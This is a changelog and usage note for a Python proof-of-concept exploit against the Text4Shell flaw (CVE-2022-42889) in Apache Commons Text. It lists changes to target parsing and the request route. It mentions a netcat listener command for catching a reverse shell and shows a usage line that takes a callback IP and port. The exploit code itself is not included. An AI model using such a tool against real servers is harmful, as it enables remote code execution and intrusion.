# Text4Shell PoC — Changelog

A Python 3 PoC for the Text4Shell (CVE-2022-42889) vulnerability, targeting
Apache Commons Text's `${script:...}` interpolation sink.

---

## v2.0 — Changes vs. Original (https://www.exploit-db.com/exploits/52261)

### Target handling
- **Flexible target argument** — accepts `host`, `host:port`, `scheme://host:port`,
  and IPv6 literals (`[::1]:port`). Host and port are parsed separately instead of
  being passed verbatim to `HTTPConnection`.
- **Configurable port** — reads from the target string, a 4th CLI argument, or
  defaults to `8080` (was hard-coded to `8080`).
- **Correct `Host` header** — appends `:<port>` when the port is not `80`.

### Request
- **Uses `GET` instead of `POST`** — the exploit query string is evaluated on the
  `GET /search?query=...` route.
- **Removed `Content-Type`, `Content-Length`, and empty `body`** — not applicable
  to a GET request.

### Robustness
- **Input validation** — rejects empty hosts and values that still contain a scheme.
- **`timeout=10`** on the HTTP connection.
- **`try/finally`** ensures the socket is closed even on error.
- **`.decode(errors="replace")`** prevents crashes on non-UTF-8 responses.
- **Improved usage message** documenting the accepted target formats.

### Usability
- **Listener reminder** — prints the `nc -lvnp <callback_port>` command to run
  before invoking the script.
- **Cleaner console output** — shows target URL, decoded payload, and response
  status/body in one place.

---

## Usage

```bash
python3 text4shell.py <target> <callback_ip> <callback_port> [target_port]
